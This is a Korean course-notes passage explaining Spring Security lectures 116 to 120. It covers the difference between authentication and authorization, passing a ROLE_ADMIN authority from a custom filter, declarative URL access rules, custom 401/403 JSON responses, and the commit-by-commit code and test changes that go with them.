코드는 바꾸지 않습니다. 115강의 `CustomAuthenticationFilter`에서 `SecurityUser`를 만드는 코드를 보면 비밀번호 자리에 빈 문자열(`""`)이 들어갑니다(`SecurityUser` 생성자가 부모 `User`에게 `""`를 넘깁니다). 그래서 **"비밀번호가 없는데 어떻게 시큐리티가 인증을 하는 거지?"** 라고 생각할 수 있는데, 강의 노트는 이것이 오해라고 짚습니다.

```java
UserDetails user = new SecurityUser(
        member.getId(),
        member.getUsername(),
        member.getName(),
        List.of()
);
```

(강의 노트의 코드는 생성자 인자에 `""`가 따로 들어간 모양이지만, 실제 115강 커밋의 `SecurityUser` 생성자는 인자가 네 개이고 `""`는 생성자 안에서 `super(username, "", authorities)`로 넘깁니다. 위 코드는 실제 커밋 기준입니다.)

**진실은 이렇습니다.**

- 애초에 **인증을 시큐리티가 하지 않습니다.** 인증(신원확인)은 우리가 우리 방식(apiKey, 엑세스 토큰)으로 합니다. 인증은 우리 방식으로 커스터마이징해야 합니다.
- 위의 `user` 객체는 시큐리티가 인증을 하기 위해 필요한 것이 아니라, **이미 인증된 `Member` 객체(actor)를 시큐리티가 이해할 수 있는 형태로 바꾼 것**뿐입니다. 그래서 비밀번호가 필요 없습니다.
- 다만 **인가는 우리 방식이 아니라 시큐리티 방식**을 따릅니다.

| | 누가 하나 | 어떻게 |
|---|---|---|
| 인증 | 우리 (`CustomAuthenticationFilter`) | apiKey·엑세스 토큰으로 회원 확인 후, 결과를 `SecurityContextHolder`에 기록 (114강) |
| 인가 | 스프링 시큐리티 | SecurityContext에 기록된 사용자 정보와 권한을 보고 판단 |

## 117강: 시큐리티가 말하는 인증과 인가의 진짜 의미 (커밋 없음)

코드는 바꾸지 않습니다. 116강에서 "인증은 우리가, 인가는 시큐리티가"라고 했는데, 여기서 말하는 인증·인가·로그인이 스프링 시큐리티에서는 정확히 무엇을 뜻하는지 정리합니다.

| 용어 | 시큐리티에서의 의미 | 한마디로 |
|---|---|---|
| 인증 | **매 요청마다** 요청에 포함된 인증정보가 유효한지 확인하고, 인증정보로부터 이 요청을 보낸 사람이 누구인지 확인하는 행위 | "이 요청을 보낸 너는 누구니?" |
| 인가 | **매 요청마다** 인증이 완료된 이후에, 해당 사용자가 현재 URL에 접근할 권한이 있는지 체크하는 행위 | "너가 누구인지는 알겠는데, 너가 가진 권한으로 원하는 목적지(액션 메서드)에 갈 수 있는지 체크해 볼게!" |
| 로그인 | 클라이언트가 자신의 username, password를 서버에 전달하여 인증정보를 응답받는 행위 | 인증과는 아예 다름 |

- **인증과 로그인은 다릅니다.** 로그인은 `POST /api/v1/members/login`처럼 username·password를 보내 apiKey·엑세스 토큰을 받는 한 번의 행위입니다. 인증은 그렇게 받은 인증정보를 **이후 매 요청마다** 확인하는 일이고, 우리 프로젝트에서는 `CustomAuthenticationFilter`가 합니다. 그래서 116강에서 본 것처럼 인증할 때는 비밀번호가 필요 없습니다.
- **시큐리티가 말하는 인가는 범위가 좁습니다.** 예를 들어 글 수정 시 요청을 보낸 사람이 작성자인지 체크하는 것(`checkActorCanModify` 같은 것)도 넓은 의미에서는 인가지만, 스프링 시큐리티에서 말하는 인가는 아닙니다. 스프링 시큐리티의 인가는 **오직 페이지(URL)의 접근 권한 체크**만 뜻합니다. 93·94강에서 넣은 "관리자만 관리자용 API를 쓸 수 있다"가 바로 이 인가에 해당합니다.

## 118강: 시큐리티가 인가를 잘 수행할 수 있도록 요청자가 관리자인지 알려 주기

117강에서 본 것처럼 시큐리티의 인가는 "이 사용자가 이 URL에 접근할 권한이 있는가"를 체크하는 것입니다. 그러려면 시큐리티가 사용자의 **권한**을 알아야 합니다. 지금까지 필터는 `SecurityUser`를 만들 때 권한 목록에 빈 리스트(`List.of()`)를 넣었으므로, 시큐리티 입장에서는 모든 사용자가 아무 권한도 없는 사람이었습니다.

이번 강에서는 93강에서 만든 `Member.isAdmin()`으로 관리자인지 보고, 관리자라면 `ROLE_ADMIN` 권한을 담아 시큐리티에게 넘깁니다. 아직 `SecurityConfig`에서 이 권한을 검사하는 규칙은 없으므로(`/**`가 모두 `permitAll`) 동작은 바뀌지 않고, 관리자용 API는 여전히 컨트롤러 안의 `isAdmin()` 체크로 막힙니다. 이 권한으로 시큐리티가 실제 인가를 하는 것은 119강입니다.

강의 노트에는 제목만 있습니다.

### 커밋 111: 관리자면 `ROLE_ADMIN` 권한을 담아 시큐리티에 전달 (118강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | `member.isAdmin()`이면 `SimpleGrantedAuthority("ROLE_ADMIN")` 하나, 아니면 빈 리스트를 권한 목록으로 만들어 `SecurityUser`에 전달 |

SecurityContext에 저장되는 인증 정보에 "관리자인가"가 권한으로 들어갑니다. 이 권한을 검사하는 규칙은 아직 `SecurityConfig`에 없으므로 API의 응답은 바뀌지 않습니다. 119강에서 이 권한으로 시큐리티가 관리자용 API의 인가를 맡습니다.

#### 코드 상세 설명

> 줄 번호는 111 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
 15  import org.springframework.security.core.GrantedAuthority;
 16  import org.springframework.security.core.authority.SimpleGrantedAuthority;
...
 23  import java.util.Collection;
...
125          Collection<? extends GrantedAuthority> authorities = member.isAdmin() ?
126                  List.of(new SimpleGrantedAuthority("ROLE_ADMIN")) : List.of();
127
128          UserDetails user = new SecurityUser(
129                  member.getId(),
130                  member.getUsername(),
131                  member.getName(),
132                  authorities
133          );
134
135          Authentication authentication = new UsernamePasswordAuthenticationToken(
136                  user,
137                  user.getPassword(),
138                  user.getAuthorities()
139          );
```

- **[125~126]** 권한 목록을 만듭니다.
  - `조건 ? 값1 : 값2`는 삼항 연산자로, 조건이 참이면 값1, 거짓이면 값2가 됩니다.
  - 조건은 93강에서 만든 `Member.isAdmin()`입니다. username이 `system`이나 `admin`이면 `true`입니다. username만 보므로, 엑세스 토큰으로 만든 `Member`든 apiKey로 DB에서 찾은 `Member`든 같은 결과가 나옵니다(93강에서 본 것처럼).
  - `SimpleGrantedAuthority`는 115강에서 본 `GrantedAuthority`(권한 하나)의 가장 단순한 구현 클래스로, 권한 이름 문자열 하나를 담습니다. 여기서는 `"ROLE_ADMIN"`입니다. 이름이 `ROLE_`로 시작하는 권한을 시큐리티는 역할(role)로 다루고, 119강의 `hasRole("ADMIN")`이 이 `ROLE_ADMIN`을 찾습니다.
  - 관리자가 아니면 빈 리스트(`List.of()`)입니다. 일반 회원은 따로 권한을 주지 않습니다.
  - 변수 타입은 `SecurityUser` 생성자의 권한 인자와 같은 `Collection<? extends GrantedAuthority>`입니다. 이 타입을 쓰려고 [15], [16], [23]의 import가 추가되었습니다.
- **[128~133]** 115강과 같고, 마지막 인자만 `List.of()`에서 [125]의 `authorities`로 바뀌었습니다.
- **[135~139]** 바뀌지 않았습니다. [138]의 `user.getAuthorities()`가 이제 관리자에게는 `ROLE_ADMIN`을 돌려주므로, SecurityContext에 저장되는 `Authentication`에도 그 권한이 들어갑니다. 117강에서 말한 시큐리티의 인가는 이 권한 목록을 보고 판단합니다.

| 경우 | 요청 | SecurityContext에 저장되는 권한 |
|---|---|---|
| 관리자로 인증 | `system`·`admin` 회원의 apiKey 또는 엑세스 토큰 | `ROLE_ADMIN` |
| 일반 회원으로 인증 | `user1`~`user3` 회원의 apiKey 또는 엑세스 토큰 | 없음 (빈 리스트) |
| 인증정보 없음 | 헤더·쿠키 없음 | 인증 정보 자체가 저장되지 않음 |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 119강: 시큐리티에서 관리자 권한을 체크하고, 액션 메서드의 수동 인가 코드 제거

118강에서 필터가 관리자에게 `ROLE_ADMIN` 권한을 붙여 시큐리티에게 넘기게 했습니다. 이번 강에서는 그 권한을 실제로 씁니다. `SecurityConfig`에 "관리자용 API(`/api/*/adm/**`)는 `ADMIN` 역할이 있어야 한다"는 규칙 한 줄을 넣으면, 관리자가 아닌 요청은 액션 메서드에 들어가기도 전에 시큐리티에게 **입구컷**됩니다. 99강에서 그려 본 "시큐리티가 먼저 인가하고, 액션 메서드는 나중에 실행"이 처음으로 현실이 됩니다. 이렇게 컨트롤러 코드 대신 설정에 규칙을 적어 두는 방식을 강의에서는 **선언적 인가 처리**라고 부릅니다.

강의 노트는 두 가지를 짚습니다.

- **`authorizeHttpRequests`에서는 위에 적은 규칙이 우선 적용됩니다.** 97강에서 본 것처럼 규칙은 위에서부터 차례로 맞춰 보고 처음 맞는 규칙이 적용됩니다. 그래서 `.requestMatchers("/api/*/adm/**").hasRole("ADMIN")`은 반드시 모든 경로에 맞는 `.requestMatchers("/**").permitAll()`보다 **위**에 있어야 합니다. 강의 노트의 표현으로는 "이 줄과 아래 줄이 바뀌면 아예 이야기가 다르다"입니다. 순서가 바뀌면 관리자용 API도 `/**`에 먼저 걸려 누구에게나 허용됩니다.
- **`*`와 `**`의 의미**

| 패턴 | 뜻 | `/api/*/adm/**`에서의 예 |
|---|---|---|
| `*` (별 하나) | 경로 한 칸만, 아무거나 | `v1`, `v2`처럼 `/api/`와 `/adm/` 사이의 **한 칸** |
| `**` (별 두 개) | 여러 칸, 아무거나 다 | `/members`, `/posts/1`, `/stats/today`처럼 `/adm/` 뒤에 오는 **몇 단계든** |

`/api/*/adm/**`에 해당하는 주소의 예는 `/api/v1/adm/members`, `/api/v2/adm/posts/1`, `/api/test/adm/stats/today`입니다. `/api/adm/...`처럼 `/api/`와 `/adm/` 사이의 한 칸이 빠지면 해당하지 않습니다.

커밋은 네 개로 나뉩니다. 112에서 규칙을 넣고, 113에서 그에 맞게 테스트를 고치고, 114에서 시큐리티가 거절할 때의 응답을 우리 형식(`resultCode`, `msg`)으로 맞추고, 115에서 이제 필요 없어진 컨트롤러 안의 관리자 체크 코드를 지웁니다.

### 커밋 112: `/api/*/adm/**`에 `hasRole("ADMIN")` 규칙 추가 (119강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `authorizeHttpRequests`에 `.requestMatchers("/api/*/adm/**").hasRole("ADMIN")` 한 줄 추가. `/**` 허용 규칙보다 위에 둠 |

관리자용 API의 인가를 시큐리티가 맡게 됩니다. `ROLE_ADMIN` 권한이 없는 요청은 이제 `ApiV1AdmMemberController`, `ApiV1AdmPostController`의 액션 메서드에 들어가지 못하고 시큐리티에서 거절됩니다.

이 커밋에서는 `ApiV1AdmMemberControllerTest`의 `다건조회, without permission`(`t3`), `단건조회, without permission`(`t4`)이 깨집니다. 두 테스트는 일반 회원 `user1`의 apiKey로 관리자용 API를 호출하고, 요청을 `ApiV1AdmMemberController`의 `getItems`/`getItem`이 처리했는지(`handler()`)와 응답 본문의 `resultCode`(`403-1`), `msg`를 검사합니다. 그런데 이제 요청이 액션 메서드에 도착하기 전에 시큐리티가 막으므로 처리한 컨트롤러가 없고, 응답도 액션 메서드 안의 `ServiceException("403-1", ...)`이 아니라 시큐리티가 만든 응답이라 우리 형식의 본문이 없습니다. 113에서 `handler()` 검사를, 114에서 응답 형식을 고칩니다.

#### 코드 상세 설명

> 줄 번호는 112 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
20                  .authorizeHttpRequests(
21                          auth -> auth
22                                  .requestMatchers("/favicon.ico").permitAll()
23                                  .requestMatchers("/h2-console/**").permitAll()
24                                  .requestMatchers("/api/*/adm/**").hasRole("ADMIN")
25                                  .requestMatchers("/**").permitAll()
26                                  .anyRequest().authenticated()
27                  )
```

- **[24]** 새로 넣은 줄입니다. 경로가 `/api/*/adm/**`에 맞는 요청은 `ADMIN` 역할이 있어야 통과합니다.
  - `*`는 경로 한 칸(`v1` 등), `**`는 그 뒤의 몇 단계든을 뜻합니다(119강 설명의 표). 그래서 `/api/v1/adm/members`, `/api/v1/adm/members/1`, `/api/v1/adm/posts/count`가 모두 이 규칙에 걸립니다.
  - `hasRole("ADMIN")`은 `Authentication`이 가진 권한(`GrantedAuthority`) 중에 `ROLE_ADMIN`이 있는지 봅니다. 역할 이름 앞에 `ROLE_`을 붙여 비교하므로, 118강에서 필터가 `new SimpleGrantedAuthority("ROLE_ADMIN")`처럼 `ROLE_`을 붙여 권한을 넣어 둔 것과 짝이 맞습니다.
  - 시큐리티는 이 권한을 114강에서 필터가 `SecurityContextHolder`에 넣어 둔 `Authentication`에서 꺼내 봅니다. 관리자(`Member.isAdmin()`이 `true`인 `system`, `admin`)면 통과하고, 일반 회원이나 로그인하지 않은 요청은 거절됩니다.
- **[24~25]** 순서가 중요합니다. 규칙은 위에서부터 맞춰 보고 처음 맞는 규칙이 적용되므로, [24]가 [25]의 `/**`보다 위에 있어야 관리자용 API가 [24]에 걸립니다. 두 줄이 바뀌면 모든 요청이 [25]에서 먼저 허용되어 [24]는 아무 일도 하지 않습니다.
- **[25]** 관리자용 API가 아닌 나머지 요청은 지금까지처럼 모두 허용합니다. 로그인이 필요한 API(글 쓰기 등)는 아직 액션 메서드 안의 `rq.getActor()`가 막습니다. 이것을 시큐리티로 옮기는 것은 120강입니다.

| 경우 | 요청 | 결과 |
|---|---|---|
| 관리자 | `GET /api/v1/adm/members`, `Authorization: Bearer {admin의 apiKey}` | [24] 통과, `getItems` 실행 |
| 일반 회원 | `GET /api/v1/adm/members`, `Authorization: Bearer {user1의 apiKey}` | [24]에서 거절, 액션 메서드 실행 안 됨 |
| 관리자용이 아닌 API | `GET /api/v1/posts` | [25]에서 허용 (이전과 같음) |

**테스트 결과**: `./gradlew test` 37개 중 2개 실패

- 실패: `ApiV1AdmMemberControllerTest > 다건조회, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회, without permission`

### 커밋 113: 관리자 API 권한 없음 테스트에서 `handler()` 검사 제거 (119강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java` | `t3`(다건조회, without permission), `t4`(단건조회, without permission)에서 처리한 컨트롤러·메서드를 검사하는 `handler()` 두 줄씩 삭제 |

강의 노트의 커밋 제목대로 "이제 관리자가 아니라면 관리자용 액션메서드에 진입하지 못하고 입구컷 당함"을 테스트에 반영합니다. 112강의 `t11`과 같은 이유입니다. 요청이 컨트롤러까지 가지 않으므로 "어느 컨트롤러의 어느 메서드가 처리했는지"는 더 이상 검사할 수 없습니다.

남은 검사(403, `403-1`, `권한이 없습니다.`)는 그대로입니다. 시큐리티가 거절할 때의 응답 본문은 아직 우리 형식이 아니므로, 이 커밋에서도 두 테스트는 계속 깨집니다. 114에서 응답 형식을 맞춥니다.

#### 코드 상세 설명

> 줄 번호는 113 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmMemberControllerTest.java`**

```java
 64      @Test
 65      @DisplayName("다건조회, without permission")
 66      void t3() throws Exception {
 67          Member actor = memberService.findByUsername("user1").get();
 68          String actorApiKey = actor.getApiKey();
 69
 70          ResultActions resultActions = mvc
 71                  .perform(
 72                          get("/api/v1/adm/members")
 73                                  .header("Authorization", "Bearer " + actorApiKey)
 74                  )
 75                  .andDo(print());
 76
 77          resultActions
 78                  .andExpect(status().isForbidden())
 79                  .andExpect(jsonPath("$.resultCode").value("403-1"))
 80                  .andExpect(jsonPath("$.msg").value("권한이 없습니다."));
 81      }
...
112      @Test
113      @DisplayName("단건조회, without permission")
114      void t4() throws Exception {
...
120          ResultActions resultActions = mvc
121                  .perform(
122                          get("/api/v1/adm/members/" + id)
123                                  .header("Authorization", "Bearer " + actorApiKey)
124                  )
125                  .andDo(print());
126
127          resultActions
128                  .andExpect(status().isForbidden())
129                  .andExpect(jsonPath("$.resultCode").value("403-1"))
130                  .andExpect(jsonPath("$.msg").value("권한이 없습니다."));
131      }
```

- **[67~75]** 관리자가 아닌 `user1`의 apiKey를 `Authorization: Bearer {apiKey}` 헤더에 실어 관리자용 회원 목록을 요청합니다. 필터가 `user1`로 인증하지만 `ROLE_ADMIN` 권한은 없으므로 112의 `hasRole("ADMIN")` 규칙에서 거절됩니다.
- **[77]** 이 줄 바로 아래에 있던 `handler().handlerType(ApiV1AdmMemberController.class)`, `handler().methodName("getItems")` 두 줄을 지웠습니다. 액션 메서드가 실행되지 않으니 처리한 핸들러가 없기 때문입니다.
- **[78~80]** 응답 검사는 그대로 남깁니다. 시큐리티가 막더라도 클라이언트가 받는 응답은 지금까지와 같아야 한다는 뜻입니다. 이 기대에 맞는 응답을 시큐리티가 내도록 만드는 것이 114입니다.
- **[112~131]** `t4`(회원 단건조회)도 같은 이유로 [127] 아래의 `handler()` 두 줄(`getItem`)을 지웠습니다.

**테스트 결과**: `./gradlew test` 37개 중 2개 실패

- 실패: `ApiV1AdmMemberControllerTest > 다건조회, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회, without permission`

### 커밋 114: 시큐리티 인증·인가 실패 응답을 `401-1`, `403-1` JSON으로 커스터마이즈 (119강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `exceptionHandling` 설정 추가. 인증 실패 시(`authenticationEntryPoint`) 401과 `401-1` JSON, 인가 실패 시(`accessDeniedHandler`) 403과 `403-1` JSON을 직접 씀 |

강의 노트의 커밋 제목대로 "스프링 시큐리티가 인증/인가에 실패했을 때 응답양식을 우리 방식에 맞게 커스터마이즈"합니다. 시큐리티가 요청을 거절할 때도 지금까지 컨트롤러가 돌려주던 것과 같은 모양(`resultCode`, `msg`)의 JSON이 나가게 되어, 112부터 깨져 있던 `t3`, `t4`가 기대하는 응답이 나옵니다.

#### 코드 상세 설명

> 줄 번호는 114 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
34                  .csrf(AbstractHttpConfigurer::disable)
35                  .addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class)
36                  .exceptionHandling(
37                          exceptionHandling -> exceptionHandling
38                                  .authenticationEntryPoint(
39                                          (request, response, authException) -> {
40                                              response.setContentType("application/json;charset=UTF-8");
41
42                                              response.setStatus(401);
43                                              response.getWriter().write(
44                                                      """
45                                                              {
46                                                                   "resultCode": "401-1",
47                                                                   "msg": "로그인 후 이용해주세요."
48                                                              }
49                                                              """
50                                              );
51                                          }
52                                  )
53                                  .accessDeniedHandler(
54                                          (request, response, accessDeniedException) -> {
55                                              response.setContentType("application/json;charset=UTF-8");
56
57                                              response.setStatus(403);
58                                              response.getWriter().write(
59                                                      """
60                                                              {
61                                                                   "resultCode": "403-1",
62                                                                   "msg": "권한이 없습니다."
63                                                              }
64                                                              """
65                                              );
66                                          }
67                                  )
68                  );
```

- **[35]** 끝에 있던 `;`를 지우고 아래로 설정을 이어 붙였습니다. `HttpSecurity`의 설정 메서드는 자기 자신을 돌려주므로 `.`으로 계속 이어 쓸 수 있습니다.
- **[36~37]** `exceptionHandling`은 **시큐리티가 인증·인가에 실패했을 때 어떻게 응답할지**를 정하는 설정입니다. 다른 설정처럼 람다로 규칙을 적습니다. 112강에서 본 것처럼 필터에서 끝나는 요청은 11강의 `GlobalExceptionHandler`가 처리해 주지 않으므로, 시큐리티가 거절하는 경우의 응답도 여기서 직접 정해야 합니다.
- **[38~52]** `authenticationEntryPoint`: **인증이 안 된 사람**(로그인하지 않은 요청)이 인증이 필요한 곳에 들어오려 할 때 실행됩니다. 117강의 말로 하면 "이 요청을 보낸 너는 누구니?"에 답하지 못한 경우입니다.
  - 람다의 세 파라미터는 요청, 응답, 발생한 인증 예외입니다. 여기서는 응답만 씁니다.
  - [42] HTTP 상태를 `401 Unauthorized`로 정합니다.
  - [43~50] 112강의 필터와 같이 텍스트 블록으로 JSON 본문을 직접 씁니다. `resultCode`와 `msg`는 지금까지 `Rq.getActor()`가 로그인하지 않은 요청에 던지던 `ServiceException("401-1", "로그인 후 이용해주세요.")`와 같게 맞췄습니다. 그래서 어디에서 막히든 클라이언트는 같은 응답을 받습니다.
  - 지금 규칙에서 이 경우는 로그인하지 않고 관리자용 API(`/api/*/adm/**`)를 부를 때입니다. 나머지 API는 아직 `/**`로 모두 허용되기 때문입니다. 120강에서 로그인이 필요한 API 전체로 넓어집니다.
- **[53~67]** `accessDeniedHandler`: **인증은 됐지만 권한이 없는 사람**이 들어오려 할 때 실행됩니다. "너가 누구인지는 알겠는데, 이곳에 갈 권한은 없다"는 경우입니다.
  - [57] HTTP 상태를 `403 Forbidden`으로 정합니다.
  - [58~65] 본문은 지금까지 관리자용 액션 메서드가 던지던 `ServiceException("403-1", "권한이 없습니다.")`와 같게 맞췄습니다. `t3`, `t4`가 기대하는 응답이 바로 이것입니다.
- **[40], [55]** 응답이 JSON이고 문자셋이 UTF-8이라고 알립니다. 본문에 한글(`로그인 후 이용해주세요.`, `권한이 없습니다.`)이 들어가므로 `charset=UTF-8`까지 적어야 클라이언트에서 글자가 깨지지 않습니다.
- 두 핸들러 모두 응답을 쓴 뒤 다음 단계로 넘기지 않으므로, 요청은 여기서 끝나고 액션 메서드는 실행되지 않습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 로그인하지 않음 | `GET /api/v1/adm/members`, 인증정보 없음 | 401, `401-1`, `로그인 후 이용해주세요.` ([38~52]) |
| 일반 회원 | `GET /api/v1/adm/members`, `Authorization: Bearer {user1의 apiKey}` | 403, `403-1`, `권한이 없습니다.` ([53~67]) |
| 관리자 | `GET /api/v1/adm/members`, `Authorization: Bearer {admin의 apiKey}` | 200, 회원 목록 |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

### 커밋 115: 관리자용 컨트롤러에서 수동으로 하던 인가 코드 제거 (119강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java` | `getItems`, `getItem`의 `rq.getActor()`와 `isAdmin()` 체크 삭제. 쓰지 않게 된 `Rq` 필드와 `ServiceException`, `Rq` import 삭제 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1AdmPostController.java` | `count`의 `rq.getActor()`와 `isAdmin()` 체크 삭제. `Rq` 필드와 `Member`, `ServiceException`, `Rq` import 삭제 |

강의 제목의 "모든 관리자 관련 액션메서드에서 수동으로 하던 인가 코드를 속 시원하게 제거"하는 커밋입니다. 112~114로 시큐리티가 관리자용 API의 인증·인가를 대신하게 되었으므로, 액션 메서드 안의 체크는 이제 실행될 일이 없는 중복입니다. 99강에서 미리 본 "미래의 소스코드"가 그대로 이루어집니다.

#### 코드 상세 설명

> 줄 번호는 115 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmMemberController.java`**

```java
18  @RestController
19  @RequestMapping("/api/v1/adm/members")
20  @RequiredArgsConstructor
21  @Tag(name = "ApiV1AdmMemberController", description = "관리자용 API 회원 컨트롤러")
22  @SecurityRequirement(name = "bearerAuth")
23  public class ApiV1AdmMemberController {
24      private final MemberService memberService;
25
26      @GetMapping
27      @Transactional(readOnly = true)
28      public List<MemberWithUsernameDto> getItems() {
29          List<Member> members = memberService.findAll();
30
31          return members.stream()
32                  .map(MemberWithUsernameDto::new)
33                  .toList();
34      }
35
36      @GetMapping("/{id}")
37      @Transactional(readOnly = true)
38      public MemberWithUsernameDto getItem(
39              @PathVariable int id
40      ) {
41          Member member = memberService.findById(id).get();
42
43          return new MemberWithUsernameDto(member);
44      }
45  }
```

- **[24]** `private final Rq rq;` 필드를 지웠습니다. `rq`는 `getActor()`로 요청자를 알아내는 데만 쓰였는데, 이제 요청자를 알 필요가 없습니다. 필드가 사라지면 `@RequiredArgsConstructor`가 만드는 생성자도 `MemberService`만 받게 됩니다.
- **[28~34]** 메서드 첫머리에 있던 다음 네 줄을 지웠습니다.

  ```java
  Member actor = rq.getActor();

  if (!actor.isAdmin())
      throw new ServiceException("403-1", "권한이 없습니다.");
  ```

  이 메서드가 실행되었다는 것 자체가 112의 `hasRole("ADMIN")` 규칙을 통과했다는 뜻이므로, 요청자는 이미 관리자입니다. 로그인하지 않았거나 관리자가 아닌 경우의 응답(401 `401-1`, 403 `403-1`)은 114에서 시큐리티가 똑같이 내 줍니다. 그래서 메서드에는 본래 할 일(회원 목록 조회)만 남습니다.
- **[38~44]** `getItem`도 같은 네 줄을 지웠습니다.
- `Member`는 [29], [41]에서 계속 쓰므로 import가 남고, `ServiceException`과 `Rq` import만 지웠습니다.

**② `ApiV1AdmPostController.java`**

```java
17  public class ApiV1AdmPostController {
18      private final PostService postService;
19
20
21      public record AdmPostCountResBody(
22              long all
23      ) {
24      }
25
26      @GetMapping("/count")
27      @Transactional(readOnly = true)
28      public AdmPostCountResBody count() {
29          return new AdmPostCountResBody(
30                  postService.count()
31          );
32      }
33  }
```

- **[18~20]** `Rq` 필드를 지웠습니다. 필드 아래의 빈 줄 두 개([19~20])는 이전부터 있던 것으로, 강의 원본 그대로입니다.
- **[28~32]** 95강에서 "입구컷" 예로 보았던 `rq.getActor()`와 `isAdmin()` 체크가 사라지고, 글 개수를 세어 돌려주는 한 줄만 남았습니다. 99강에서 본 "미래의 소스코드"와 같은 모습입니다.
- 이 파일에서는 `Member`도 더 이상 쓰지 않으므로 `Member`, `ServiceException`, `Rq` import를 모두 지웠습니다.

**인증/인가 과정의 변화** (99강 표와 같은 요청)

| 114까지 | 115부터 |
|---|---|
| 1. `GET /api/v1/adm/posts/count` 요청 발생 | 1. `GET /api/v1/adm/posts/count` 요청 발생 |
| 2. 시큐리티 인가 통과 후 `count` 실행 | 2. 스프링 시큐리티 작동: 인증(`CustomAuthenticationFilter`), 인가(`hasRole("ADMIN")`) |
| 3. (메서드 안에서) `rq.getActor()`, `isAdmin()`으로 한 번 더 체크 | 3. `ApiV1AdmPostController::count` 실행 |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 120강: 로그인하지 않은 요청은 시큐리티가 입구컷

119강에서는 관리자 권한 체크를 시큐리티로 옮겼습니다. 이번에는 **로그인했는지(인증되었는지)** 체크도 옮깁니다. 지금까지는 `SecurityConfig`의 `/**` 규칙이 관리자용이 아닌 모든 요청을 허용했기 때문에, 로그인이 필요한 API(글 쓰기·수정·삭제, 댓글 쓰기·수정·삭제, 내 정보)는 액션 메서드 안의 `rq.getActor()`가 직접 `401-1`을 던져 막았습니다.

이번 강에서는 규칙을 반대로 뒤집습니다. `/api/` 아래 요청은 기본적으로 **인증된 사용자만** 허용하고, 로그인 없이도 써야 하는 API(글·댓글 조회, 로그인·로그아웃, 회원가입)만 골라서 `permitAll`로 열어 둡니다. 이제 로그인하지 않은 사람의 요청은 액션 메서드에 들어가지도 못하고, 119강에서 만든 `authenticationEntryPoint`가 `401-1`로 응답합니다.

커밋은 두 개입니다. 116에서 규칙을 바꾸고, 117에서 그에 맞게 테스트를 고칩니다.

### 커밋 116: `/api/*/**`는 로그인 필수, 공개 API만 `permitAll` (120강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | 공개 API(글·댓글 `GET`, 로그인·로그아웃, 회원가입 `POST`)를 `permitAll`로 나열하고, 그 밖의 `/api/*/**`는 `authenticated()`, 나머지 요청은 모두 `permitAll`로 변경. `/favicon.ico`, `/h2-console/**`, `/**` 규칙 삭제 |

강의 노트의 커밋 제목대로 "시큐리티에서 선언적으로 인가 처리(인증된 사용자인지 체크)"합니다. 로그인이 필요한 API를 로그인하지 않고 부르면 이제 시큐리티가 `401-1`로 막습니다.

이 커밋에서는 `ApiV1PostControllerTest`의 `글 쓰기, without authorization header`(`t10`)가 깨집니다. 이 테스트는 인증정보 없이 글 쓰기를 요청하고, 요청을 `ApiV1PostController`의 `write`가 처리했는지(`handler()`)도 검사합니다. 응답(401, `401-1`, `로그인 후 이용해주세요.`)은 119강의 `authenticationEntryPoint`가 똑같이 내 주지만, 요청이 액션 메서드에 도착하지 않으므로 `handler()` 검사가 맞지 않습니다. 117에서 고칩니다.

#### 코드 상세 설명

> 줄 번호는 116 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
 6  import org.springframework.http.HttpMethod;
...
21                  .authorizeHttpRequests(
22                          auth -> auth
23                                  .requestMatchers(
24                                          HttpMethod.GET,
25                                          "/api/*/posts",
26                                          "/api/*/posts/{id:\\d+}",
27                                          "/api/*/posts/{postId:\\d+}/comments",
28                                          "/api/*/posts/{postId:\\d+}/comments/{id:\\d+}"
29                                  ).permitAll()
30                                  .requestMatchers(
31                                          "/api/*/members/login",
32                                          "/api/*/members/logout"
33                                  ).permitAll()
34                                  .requestMatchers(
35                                          HttpMethod.POST,
36                                          "/api/*/members"
37                                  ).permitAll()
38                                  .requestMatchers("/api/*/adm/**").hasRole("ADMIN")
39                                  .requestMatchers("/api/*/**").authenticated()
40                                  .anyRequest().permitAll()
41                  )
```

- **[6]** `HttpMethod`는 `GET`, `POST` 같은 HTTP 메서드를 나타내는 스프링의 상수 모음입니다. [24], [35]에서 씁니다.
- **[23~29]** 글·댓글 **조회**는 로그인하지 않아도 됩니다.
